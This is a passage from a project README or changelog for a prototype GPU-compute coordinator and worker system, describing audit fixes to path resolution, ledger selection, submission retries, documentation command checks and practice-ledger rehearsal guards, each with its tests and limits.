- **A relative program couldn't start:** `LLAMA_CLI=bin/llama-cli`, or a relative folder on `PATH`: `could not start llama-cli (No such file or directory)`.
- **A bare name ran a different program than the one checked.** `LLAMA_CLI=llama-cli` with the file in the worker's folder: `run_files` (`run-files-v1`) checked that file, then the start looked the name up on `PATH` and ran another `llama-cli`. Shown with one in a folder anyone could write, which `run_files` would have refused.

Now the worker makes both paths full from its own folder before it checks, hashes and runs them, without following links (so `run-link-v1`'s rule, run the name as written, still holds), and `llm_runner.run` does the same itself and never looks a bare name up on `PATH`. Relative paths count from the folder you start the worker in (`prototype/` in the Quick start).

**Proof:** `tests/test_run_paths.py`, 11 tests; **9 fail on 0.5.162** (the other 2 are guards: a missing model is still refused, and the fake really fails when its model isn't there). They cover the documented `./models`, a relative `LLAMA_CLI`, a relative folder on `PATH`, a bare name with another `llama-cli` on `PATH` (including one in a folder anyone can write), "ready" followed by a job that really runs, links kept by name, and the runner on its own. The fix was broken on purpose 8 ways: **8 of 8 caught** (each of the four full-path steps removed, links followed instead in either place, a bare name looked up on `PATH` again, the private folder dropped). A ninth change, falling back to `PATH` when `LLAMA_CLI` names a missing file, is older behaviour this change doesn't touch.

**Limits:** fake llama-cli only; nothing ran on a GPU. The worker reads relative paths from the folder it was started in, so a cron line or service must start it from `prototype/` (or use full paths), the same as `DATABASE_PATH` for the coordinator.

## Programs reached through a link (0.5.162, `run-link-v1`)

Code audit, eighty-eighth pass, the follow-up 0.5.161 noted: `python -m app.gpu_run` followed every link to the real file and started that file **by its real name**. Two things went wrong:

- **A venv's Python ran outside its venv.** A venv's `bin/python` is a link to the system Python, and Python finds its venv by looking for `pyvenv.cfg` next to the name it was started by. Shown on 0.5.161 with a real venv on this cloud machine: `gpu_run ... -- .venv/bin/python -c "import fastapi"` recorded `argv[0]` as `/usr/local/bin/python3.13`, the test printed `sys.prefix` `/usr/local`, and the import failed (`ModuleNotFoundError`). A Python test script on a rig set up with a venv would have run without the rig's packages. (`llama-cli` is a real file, so AI test runs were not affected.)
- **The sudo refusal only read the name you typed.** `gpu_run` refuses `sudo`, `su`, `doas`, `pkexec` and `runuser`, but a link with another name (`./my-test` → `sudo`) was started anyway.

Now the real file behind the link is still the one that is hashed (`program_sha256`) and the one the kernel starts, but it is given the path you wrote as its own name, so a venv's Python finds its venv. The report keeps both: `command.argv[0]` is the path as written (made a full path, links not followed) and the new `command.program` is the real file that ran. The link is followed once, so pointing it somewhere else mid-run doesn't change what runs or what the hash describes. A link whose real file is one of the five privilege tools is refused, naming both: `refusing to run my-test: it leads to sudo, and this tool never uses elevated privileges.` The report format stays `bnh-gpu-run/1` (one field added; `phase3_check` reads older reports as before).

**Proof:** the same command on 0.5.162: `argv[0]` is the venv's `bin/python`, `sys.prefix` is the venv, and `fastapi` imports. `tests/test_gpu_run_links.py`, 14 tests; **all 14 fail on 0.5.161**. They cover a venv's Python finding its venv (a small venv built in the test, with a module only it has), the file that ran (read from `/proc/self/exe`) being the hashed one, the link repointed just before and just after hashing, a relative link, a plain file unchanged, a link to each of the five privilege tools and a chain of two links refused before anything runs, and the command line writing no report. The fix was broken on purpose 11 ways: **11 of 11 caught** (the first round caught 10; the miss, hashing through the link instead of the file it led to, is now caught by the "repointed just before hashing" test). `tests/test_card_lock_tools.py`, which failed under a venv last hour for this exact reason, passes.

**Limits:** a renamed *copy* of sudo (not a link) is still only caught by name. The program gets the written path as its name; a program that reads `/proc/self/exe` instead still sees the real file. Software only; nothing ran on a GPU.

## Operator tools open the coordinator's ledger (0.5.161, `tool-ledger-v1`)

Code audit, eighty-seventh pass: which file does an operator tool change when you don't pass `--db`? The coordinator opens `DATABASE_PATH` (from the shell or `.env`, else `./data/prototype.sqlite3`). The eight tools that take `--db` (`workers`, `incident`, `backup make` and `restore`, `rewards report` and `verify`, `ledger_copy export`, `ledger_format check`, `review`, `vouches`) ignored it and always used `./data/prototype.sqlite3`.

With the ledger kept somewhere else, that was a safe failure ("database not found") only while nothing sat at the default path. With an older ledger still there (from the Quick start, say), the tools worked on that file and reported success. Shown on 0.5.160 from the command line, with `DATABASE_PATH=./srv/ledger.sqlite3` and an old `./data/prototype.sqlite3` next to it: `python -m app.incident pause --reason "leaked key"` printed `PAUSED at ...`, but the paused file was the old one; the ledger the coordinator serves was not paused, so it would have kept handing out work during the incident. The same slip let `workers enroll` make codes the coordinator never heard of, and `backup restore` put a backup where no coordinator reads it.

Now every one of these tools picks its ledger the way the coordinator does: `--db` if you give it, else `DATABASE_PATH` (the shell's value first, then `.env`), else `./data/prototype.sqlite3`. The tools that change a ledger (`incident pause`/`resume`, `workers enroll`/`revoke`, `backup make`/`restore`, `rewards report`, `ledger_copy export`) print one line on stderr when you didn't pass `--db`, like `ledger: srv/ledger.sqlite3 (from DATABASE_PATH, as the coordinator uses; --db to use another file)`. "database not found" now says where the path came from. `--help` says the same for each `--db`. `practice_ledger` still needs `--db` every time, on purpose.

**Proof:** `tests/test_tool_ledger.py`, 28 tests; **27 fail on 0.5.160** (the one that passes is a guard: `--db` still wins). They cover the pause and the enrollment code landing in the right file, `.env` and shell values, the old default when nothing is set, all ten tool commands looking at `DATABASE_PATH` and never touching or creating the old file, and every `--db` help line. The fix was broken on purpose 8 ways: 8 of 8 caught. The command-line run above, repeated on 0.5.161: the `ledger:` line names `srv/ledger.sqlite3`, and that file is the one paused.

**Limits:** a relative `DATABASE_PATH` (like `./srv/ledger.sqlite3`) is read from the folder you run the tool in, exactly as for the coordinator; run both from `prototype/`, or use a full path. The tools still can't tell which file a *running* coordinator has open; the `ledger:` line is there so you can check.

## A finished result survives a coordinator restart (0.5.160, `submit-retry-v1`)

Code audit, eighty-sixth pass: what happens to work a rig finishes while the coordinator is restarting (an update, a reboot, a crash that a service manager brings back)? Jobs and leases already survive the restart (they live in the ledger); the result in the rig's hands did not.

Shown on 0.5.159 with a real `uvicorn` coordinator and a real worker process: the worker took a job, the coordinator was stopped 2 s later and started again on the same ledger at 9 s, and the job finished at 6 s. The worker's submit got "connection refused" and it stopped at once (`Stopped: could not reach the coordinator (ConnectError).`), throwing the finished result away. The job stayed leased to that rig until the lease ran out and then went to another rig; for a re-check or hidden test, a lease that runs out counts as "dropped" in `audit_follow_through`, so restarting the coordinator could make honest rigs look like they skip checks. On an RX 470 an AI job is minutes of card time.

Now the worker keeps a finished result and sends it again when the coordinator can't be reached or its reply is cut off: it waits 2, 4, 8, 16 and then 30 s between tries, **at most 300 s in all** (`SUBMIT_OUTAGE_SECONDS` in `demo_worker.py`), and never past the job's own deadline. It prints `Couldn't send the result: ... Keeping it and trying again in N s.` each time, and if the coordinator is still gone at the end, says which job's result was not delivered. Sending it again is safe: the coordinator treats the same rig sending the same answer as a replay (`idempotent_replay: true`, paid once). That also covers a submit that arrived but whose reply was lost.

Only failed connections count (`httpx` transport errors: refused, reset, timed out). Not retried, on purpose:

- a reply that breaks the worker's limits (too big, compressed, too slow, not JSON): that is a coordinator or proxy misbehaving, and `worker-input-v1` stops on it as before;
- asking for work (`/v1/jobs/next`): nothing is lost when that fails, and the worker's loop or timer runs it again;
- any answer the coordinator does give, such as `409` when the lease already ran out during the outage: one more try changes nothing.

**Proof:** `tests/test_submit_retry.py`, 15 tests; **13 fail on 0.5.159** (the 2 that pass are guards: limit breaches and claims stay unretried). One runs against the real coordinator: the first submit is accepted and its reply dropped, the worker sends it again, and the ledger holds one result, paid once. The fix was broken on purpose 11 ways: 11 of 11 caught. The real-process run above, repeated on 0.5.160: two waits (2 s, 4 s), then `200 ... "status": "accepted"`, and the ledger shows the rig's result.

**Limits:** an outage longer than 300 s (or past the job's deadline) still loses the result; the worker doesn't save it to disk to send after it is restarted. A lease can run out during the outage, and then the coordinator gives the job to someone else (the worker reports the `409`).

## Commands written in the docs (0.5.159, `docs-commands-v1`)

Code audit, eighty-fifth pass: `help-text-v1` checks what `--help` says; this checks the other direction, that a command written in the docs is one the code accepts. You copy commands from `docs/plan/USER_TODO.md`, this README, the incident plan and the site pages, so a renamed flag or a misspelled subcommand there fails the moment you need it.

`tests/test_docs_commands.py` reads every `.md`, `.html`, `.yml` and `.sh` file in the repo except the history files (build log, roadmap, task list and changelog, which describe how things were), finds each `python -m app.<name> ...` and `python demo_worker.py ...` (about 400 today, with about 290 flags), and checks that the tool exists, that a word where a subcommand goes is one of its subcommands, and that every `--flag` before a bare `--` is in that tool's `--help`. `<placeholders>` are skipped, backslash-continued lines are read as one command, and what follows `--` (llama-cli's options after `gpu_run ... --`) is left alone.

Found on 0.5.158 and fixed:

- The release-folder section above (and the changelog) said planted code ran when the worker started, and named the worker as a module `app.worker`. There is no such module (pasting that command fails with "No module named app.worker"); the worker is `python demo_worker.py`.
- `python demo_worker.py --help` said `--coordinator-key` defaults to "pin it on first contact". Since 0.5.118 (`first-contact-v1`) that is only true for a coordinator on this machine; one on another machine needs the key, `--expect-fingerprint` or `--trust-first-contact`. The help now says so, and `--url` and `--worker-id` have help lines.

**Proof:** 17 tests; 2 fail on 0.5.158 (the wrong command and the worker help). The checker was broken on purpose 11 ways (flag prefixes, continued lines, `--`, HTML tags, missing tools, unknown subcommands, no files read, flags never checked, USER_TODO skipped, and both fixes undone): 11 of 11 caught.

**Limits:** it checks names, not meaning: a command with real flags in the wrong order, or a flag with a wrong value, still passes. Commands written without `python -m app.` (for example in prose) aren't found.

## The rehearsal only runs on a practice ledger (0.5.154, `practice-ledger-v1` / `rehearsal-target-v3`)

Code audit, eightieth pass, closing the last gap 0.5.153 listed under its limits. **The real coordinator on day one, before its first rig joins**, has no rig, no result and no enrollment code, so from the outside it looks exactly like a test coordinator. Shown on 0.5.153: `rehearsal --url` ran all 29 checks on a brand-new real ledger, and `GET /v1/rewards/report?sign=true` then returned a **signed** report paying the two made-up rehearsal workers 5 points, ready for the public logbook.

Now a ledger says what it is for:

    python -m app.practice_ledger make --db ./data/practice.sqlite3     # a NEW file only
    DATABASE_PATH=./data/practice.sqlite3 python -m app.serve --port 8001
    OPERATOR_TOKEN=... python -m app.rehearsal --url http://127.0.0.1:8001 --allow-writes --out rehearsal.json
    python -m app.practice_ledger status --db ./data/practice.sqlite3   # exit 0 practice, 1 not

- **`make` only creates a new file** and writes one record into it (`practice_ledger_marked`), for good; there is no command to remove it. It refuses any file that already exists, even an empty one (the coordinator makes its ledger the first time it starts, so an empty file can be the real ledger on day one, maybe being served right now; the first version of this pass allowed that, and the real `uvicorn` check caught it), the path the real coordinator is set to use (`DATABASE_PATH` from the environment or `.env`, else `./data/prototype.sqlite3`), and backups. Run on a file that is already a practice ledger, it just says so. Beneath that, the ledger itself refuses the mark once it holds any rig, code, job or result.
- **The rehearsal needs `practice_ledger: true`** on operator health (`GET /v1/operator/health`, a new field), checked first, before anything is enrolled or queued. A coordinator too old to report it is refused. The older checks (no live rig, no real results, no unused code, `no_rig_joined`) all still apply. `--local` makes its throwaway ledger a practice ledger too. Reports carry `target_rule: rehearsal-target-v3`.
- **Nothing earned on a practice ledger can be signed or published.** A reward report built from one carries `practice_ledger: true` (covered by `report_sha256`, so it can't be edited out unseen); real reports keep their exact shape and hashes. `rewards report --sign` and `?sign=true` refuse it, and record nothing; `publish_report add` refuses one even if it was signed some other way.
- **The opposite mix-up gets a warning**: a coordinator started on a practice ledger logs "serving a practice ledger: its points are never signed or published; if this should be the real coordinator, check DATABASE_PATH".

**Proof:** `tests/test_practice_ledger.py`, 23 tests (the whole file errors on 0.5.153: the tool didn't exist; the core case was shown on 0.5.153 by a script, above). A brand-new real ledger is refused with nothing written; a practice ledger can be rehearsed on again and again; a practice ledger with a real rig is still refused; a coordinator that doesn't report the field is refused; `--local` uses a practice ledger; `make` creates, says "already" the second time, refuses an existing empty ledger (even while a coordinator serves it), the real `DATABASE_PATH` (also written another way), a ledger with a rig, code, job or result, and a backup; `status` never creates a file; the startup warning; practice reports say so and real ones keep their shape; signing (function, coordinator, CLI) and publishing refuse practice reports. **Deliberate breaks: 15 of 16 caught**: the practice check off, a missing field accepted, the sign and publish gates off, the report flag never set, the ledger's history check off, jobs not counted, health always true, `--local` not marked, the startup warning off, "already" not reported, existing files allowed, the `DATABASE_PATH` check off or compared without resolving, the old rule name. The 16th (dropping `status`'s "file exists" check) changes nothing: opening a missing file read-only already refuses and creates nothing. A first round looked like 16 of 16, but only because two old tests still expected the old rule name and failed for every break. With those updated, 5 were missed; three more tests closed four of them, and the fifth is the one that changes nothing. **Two real `uvicorn` coordinators** on this cloud machine: the brand-new real one was refused ("this coordinator's ledger isn't a practice ledger ..."); the practice one passed 29 of 29 twice; signing it was refused by the CLI (exit 2) and by `?sign=true` (422); its log has the warning; no tracebacks.

**Limits:** the mark lives in the ledger file, so a coordinator that lies on its health page (or a ledger edited by hand) still fools the rehearsal: this stops a slip, not a liar. If you make a practice ledger at your real `DATABASE_PATH` while a different `DATABASE_PATH` is set in that shell, `make` can't tell; the real coordinator then logs the warning when it starts, and none of its points can be signed until you move to a new file. A backup of a practice ledger is a practice ledger too. Software only; nothing ran on a GPU.

## Inviting a rig through the API follows the same rule (0.5.156, `practice-guard-v2`)

Code audit, eighty-second pass: the gap 0.5.155 listed under its limits. The CLI refuses to invite a rig to a practice ledger unless you say `--practice`, but **`POST /v1/enrollments` only added a note to its reply**. Shown on 0.5.155 by the new tests: the same slip made through a script or `curl` (the real coordinator started on the practice file) still made a working code, and a friend's rig could join and work for points that can never be signed.

- **On a practice ledger the request must say `"practice": true`.** Without it: `409`, nothing made, and the reply says why and to check `DATABASE_PATH`. With it: the code, plus `practice_ledger: true` as before. The rehearsal sends it (it has already read `practice_ledger: true` on operator health).
- **On a real ledger `"practice": true` is refused** (`409`, nothing made), so it can't be sent out of habit. Leaving it out, or sending `false`, is the old request with the old reply, key for key.
- **Only JSON `true` or `false`.** `"true"`, `1`, `"yes"` or `null` is a malformed request (`422`), nothing made, on either kind of ledger.
- The refusal comes after the operator token check, so a stranger can't learn from it which kind of ledger it is, and it never shows a file path. The CLI and the API share one refusal text (`app/workers.py`), each with its own flag name.

    printf 'X-Operator-Token: %s\n' "$OPERATOR_TOKEN" | curl -s -H @- \
         -H 'Content-Type: application/json' \
         -d '{"owner": "tester", "practice": true}' http://127.0.0.1:8001/v1/enrollments

**Proof:** `tests/test_practice_guard.py`, now 38 tests (19 new); **18 fail on 0.5.155**. Two older test helpers that invite a "friend's" rig to a practice ledger now read operator health and say so, like a careful script would. **Deliberate breaks: 11 of 11 caught** (either refusal off, a lax or nullable flag, the rehearsal not saying so, the checks moved after the code is made, the wrong ledger name, no `DATABASE_PATH` hint, the CLI's flag name in the API's text, the real-ledger refusal not saying nothing was made, the old rule name). A first round caught 10: the 11th (the API calling the ledger "api") changed only the wording, and a test now pins it. **Real `uvicorn` coordinators** on this cloud machine: practice ledger without the flag `409`, with `"true"` as a string `422`, with `true` a code; real ledger with `true` `409`, without it a code with the old keys; one code in each ledger afterwards (only the allowed requests made one); a live rehearsal on a fresh practice ledger passed 29 of 29; no tracebacks.

**Limits:** a script that always sends whatever the health page says (as the test helpers do) gets no protection from this: it's a guard against forgetting, not against automation that's told to agree. Software only; nothing ran on a GPU.

## Real rigs are told when they join a practice ledger (0.5.155, `practice-guard-v1`)

Code audit, eighty-first pass: the opposite mix-up 0.5.154 left to one log line. **The real coordinator started with the practice ledger's `DATABASE_PATH`** looked normal to everyone but its log: `python -m app.workers enroll --owner friend` made a code there without a word, the friend's rig registered and could run real jobs for days, and none of those points could ever be signed or published. The rig printed nothing about it.

- **Inviting a rig to a practice ledger needs `--practice`.** `workers enroll` on a practice ledger without it is refused (exit 2, nothing made), and the message says to check `DATABASE_PATH`. With it, the code is made and stderr says "Test rigs only". `--practice` on a real ledger is refused too (exit 2, nothing made), so the flag can't be typed out of habit and a test rig can't slip into the real books that way. `list`, `revoke` and `near` never need it.
- **The operator API says so.** `POST /v1/enrollments` (what the rehearsal uses) on a practice ledger answers with `practice_ledger: true` and a `practice_notice`. *(0.5.156: and since then it is refused without `"practice": true`, see the next section.)*
- **The rig says so, every time it starts.** Registration replies (first registration and every later start with a saved key) carry `practice_ledger: true` on a practice ledger, and `demo_worker.py` prints, in its own fixed words: `WARNING: this is a PRACTICE coordinator (a rehearsal ledger). Points this rig earns here are never signed or published. If you expected real points, stop the worker and ask the operator to check their DATABASE_PATH`. Only a JSON `true` counts, and nothing the coordinator wrote is printed.
- **Real ledgers are unchanged:** their enrollment and registration replies keep their exact keys, and `enroll` prints what it printed before.

**Proof:** `tests/test_practice_guard.py`, 19 tests; **13 fail on 0.5.154** (the other 6 check that real ledgers and the rehearsal are unchanged, and pass on both, as they should). **Deliberate breaks: 14 of 14 caught** (the CLI's practice check, either refusal, the refusal's exit code, the CLI notice, the API note, the registration note off or always on, the saved-key update path, the startup read, the worker trusting any truthy value, either worker path staying silent, the worker echoing the coordinator's text). **Real `uvicorn` coordinators** on this cloud machine: on a practice ledger, `enroll` without `--practice` was refused (exit 2), with it a code was made; the real `demo_worker.py` printed the warning on its first registration and again on its next start with the saved key; the API reply carried the flag; a live rehearsal still passed 29 of 29. On a real ledger, `--practice` was refused, a normal `enroll` worked and the worker printed no warning. No tracebacks.

**Limits:** the rig's warning trusts the coordinator (a coordinator that leaves the flag out says nothing; the job signatures and the pinned key are unchanged). A rig enrolled through the API instead of the CLI isn't refused, only told *(closed in 0.5.156, next section)*. Software only; nothing ran on a GPU.

## The rehearsal waits for unused enrollment codes and reports rigs that join mid-run (0.5.153, `rehearsal-target-v2`)

Code audit, seventy-ninth pass, closing the gap 0.5.152 listed under its limits. **The operator has made an enrollment code for a friend's rig (`python -m app.workers enroll`) that the friend hasn't used yet.** That coordinator has no rig and no results, so `rehearsal-target-v1` let the rehearsal run. The friend's rig could then register in the middle of the run, take a rehearsal job and earn points beside two made-up rehearsal owners, and the report still said "all passed".

- **Operator health counts waiting codes.** `GET /v1/operator/health` has a new `enrollments` block: `unused` (codes made, not used, not expired) and `last_expires_at` (when the last of them runs out). Read-only, operator-only.
- **The rehearsal refuses while one is waiting** (exit 1, `STOPPED: ...`, nothing enrolled or queued, no code made). The message says when the last code expires, for a test coordinator where that's the only reason. A coordinator that doesn't report the block (older code) is refused too, because it can't rule out a waiting code.
- **It looks again at the end.** After revoking its own workers it reads operator health once more. A rig that registered, or a code that was made, while the run went on fails the new `no_rig_joined` check (`expected {"live_rigs": 0, "unused_codes": 0}`), so the report can't say "all passed", and the detail says to look at `python -m app.workers list` and that rig's results before signing the next report. Its own workers whose revoke failed aren't counted here (`workers_revoked` already reports those). If that last read fails, the run stops with "... at the end" instead of crashing.
- **Its own codes last 60 s** (the shortest the coordinator allows, was 600 s), so a code left by a run cut off between "make code" and "register" blocks the next rehearsal for a minute at most.
- The rehearsal now runs **29 checks** (28 before + `no_rig_joined`). Reports carry `target_rule: rehearsal-target-v2`.

**Proof:** `tests/test_rehearsal_codes.py`, 11 tests, **all 11 fail on 0.5.152**: health counts only unused, unexpired codes; a friend's unused code refuses the run with nothing changed (not even a code made); the run works once it expires; used codes never block (3 runs in a row); its own codes last 60 s and a leftover one clears after a minute; an older coordinator without the block is refused; a rig registering mid-run and a code made mid-run each fail `no_rig_joined`; a clean run passes it; a failed revoke isn't blamed on a joiner; an unreadable health page at the end stops cleanly with the workers still revoked. Deliberate breaks: the code refusal off, a missing block accepted, expired codes counted, used codes counted, 600 s codes, own unrevoked workers counted as joiners, unused codes ignored at the end, the end check never run, the end-of-run stop re-raised as a crash, the old rule name, the expiry time dropped from the message: **11 of 11 caught** (the crash one only after adding the last test; the first round caught 10 of 11). **Real `uvicorn` coordinator** on this cloud machine with its own `DATABASE_PATH`: 2 rehearsals passed 29 of 29; after `python -m app.workers enroll --owner alice --ttl 60` the 3rd was refused ("1 unused enrollment code(s) ... wait until the last code expires: 2026-12-11 23:15:14 UTC"); 62 s later the 4th passed 29 of 29. No tracebacks in the coordinator log.

**Limits:** still trusts what the coordinator says. A rig that registers during the run is now *reported* afterwards, not *prevented* (the run doesn't stop the moment it joins); if it was handed a rehearsal job the run already stopped, as before. A real coordinator that never had a rig, a result or a code still passes (closed in 0.5.154, above: the rehearsal now needs a practice ledger). Software only.

## The rehearsal only runs on a test coordinator (0.5.152, `rehearsal-target-v1`)

Code audit, seventy-eighth pass: **`python -m app.rehearsal --url` pointed at the real coordinator.** The rehearsal enrolls two workers and queues small jobs that earn simulated points. Its only safety check was "no queued jobs", and its own help text suggested running it "on the rig, before the real workers start". Shown on 0.5.151 with an in-process coordinator and with a real `uvicorn` one:

- With a real rig registered and polling (nothing queued at that moment), the rehearsal ran all 28 checks. The rig could have been handed a rehearsal job between "queue" and "claim".
- After it, the real ledger held two made-up owners (`rehearsal-...-owner0/1`) with 5 confirmed points between them. `GET /v1/rewards/report` listed them beside the real rig, ready to be signed and published in the public logbook.
- A rig that had done real work and was then revoked didn't stop it either.

Now, before enrolling anything, the rehearsal also refuses (exit 1, `STOPPED: ...`, nothing enrolled or queued):

- while **any rig is registered and not revoked**: polling, just registered, or offline for days (it will come back). Workers an interrupted rehearsal left behind count too; the message says `python -m app.workers revoke <worker_id>`;
- while the ledger holds **any accepted result from a worker that isn't a rehearsal worker** (only the exact shape `rehearsal-<letters/digits>-gpu0` or `-gpu1` counts). It pages through the operator's live `/v1/ledger`, 1,000 results a page, and calls a ledger with more than 20,000 results "not a test ledger".

A ledger that only ever saw rehearsals stays usable: real `uvicorn` run, 3 rehearsals in a row passed 28 of 28; after a real rig registered the 4th was refused ("1 rig(s) are registered and not revoked"); after that rig was revoked the 5th was refused ("1 result(s) from workers that aren't rehearsal workers"). After a `--url` run the summary adds "That coordinator's ledger now holds rehearsal workers and points: keep it for rehearsals". The report carries `target_rule: rehearsal-target-v1`. A `run_id` the check wouldn't recognise is refused when the tool is built in code.

**Proof:** `tests/test_rehearsal_target.py`, 11 tests, **10 fail on 0.5.151** (the 11th, three runs in a row on one test ledger, passes on both). Deliberate breaks: live-rig check off, results scan skipped, every result counted as a rehearsal's, any `gpuN` accepted, only the first page read, the too-big limit passing, `run_id` unchecked, the summary line dropped, revoked rigs counted as live, only "active" rigs counted, `target_rule` dropped, the message not naming `DATABASE_PATH`, and `$` instead of `\Z`: **12 of 13 caught**; the 13th changes nothing (the pattern is only used with `fullmatch`).

**Limits:** it reads what the coordinator says, so it guards against a slip, not a lie. An enrollment code made but not yet used doesn't stop it (closed in 0.5.153, above), so a rig that registers *during* the run is only caught if it is handed a rehearsal job (it then stops, as before). A real ledger that has never had a rig (the real coordinator started early) passes, and the rehearsal's results stay in it: start the real coordinator with its own `DATABASE_PATH`. Software only.

## Two-worker rehearsal (Track F prep, `bnh-rehearsal/1`)

Track F asks to show dispatch to two workers, accepted and rejected receipts, and how the coordinator handles duplicate, malformed, expired and replayed submissions. `python -m app.rehearsal` does that list from the outside, over HTTP, acting as two workers (`<run id>-gpu0`, `<run id>-gpu1`) that each get a one-time enrollment code:

    # Anywhere, no setup: a throwaway coordinator with a temporary database
    python -m app.rehearsal --local --out rehearsal.json

    # Against a running PRACTICE coordinator with its OWN database, never the real one
    # (it enrolls workers and queues jobs that earn simulated points; since 0.5.154 only on
    # a practice ledger, whose points are never signed or published)
    python -m app.practice_ledger make --db ./data/practice.sqlite3
    DATABASE_PATH=./data/practice.sqlite3 python -m app.serve --port 8001
    OPERATOR_TOKEN=... python -m app.rehearsal --url http://127.0.0.1:8001 --allow-writes --out rehearsal.json

It runs 29 checks (28 before 0.5.153) with tiny `demo:sha256` jobs, one job at a time: both workers' honest answers accepted; a tampered and an expired job refused by the worker's own check; a duplicate accepted as a replay and paid once (`200`); a changed answer or another worker's answer after acceptance (`409`); a job leased to someone else (`403`); a bad result hash, a missing field, a body that isn't JSON, impossible timestamps, an unknown receipt version (`422`); no key or a made-up key (`401`); an unknown job (`404`); a valid receipt from job 3 replayed onto job 4 (`422`, job 4 still leased); a wrong answer (`422`, job requeued, then done by the other worker); answering before claiming (`409`); answering after a 10 s deadline (`410`); then the ledger's own consistency checks, no rehearsal job left open, both workers revoked, and (0.5.153) no other rig registered and no code made while it ran. Each check records what it sent, the expected and actual status, and the coordinator's message.

Refuses to start if `--out` exists in any form or its folder is missing (0.5.133), with `--url` but without `--allow-writes` or without `OPERATOR_TOKEN` in the environment (never on the command line), while the coordinator has queued jobs, or (0.5.152, `rehearsal-target-v1`) while any rig is registered and not revoked or the ledger holds a result from a worker that isn't a rehearsal worker, or (0.5.153, `rehearsal-target-v2`) while an enrollment code is made but not used yet, or (0.5.154, `rehearsal-target-v3`) unless the coordinator's ledger is a practice ledger. If someone queues a job mid-run and a rehearsal worker is handed it, it stops without running it, and revoking the worker puts that job back in the queue. Worker keys and the operator token never go in the report. Exit code 0 = every check passed, 1 = a check failed or the run stopped early, 2 = refused to start.

`proves_gpu` and `proves_inference` are always false: it tests the coordinator's rules, with SHA-256 sums done on the CPU. Run in-process by `tests/test_rehearsal.py` (12 tests, including a coordinator that accepts any answer, which the rehearsal flags) and once against a real `uvicorn` coordinator on this cloud machine (28 of 28, about 11 s because the expiry check really waits). Running two real workers on the two RX 470s is still Track F's own step.

## Not implemented

- Real model inference on RX 470.
- Public deployment security: TLS, DDoS protection and abuse prevention beyond the simple per-address limits above. Workers authenticate with per-worker keys; queuing jobs needs a submitter or operator token.
- Ethereum ERC-20 integration or reward distribution.

Treat this as an engineering starter, not production infrastructure.
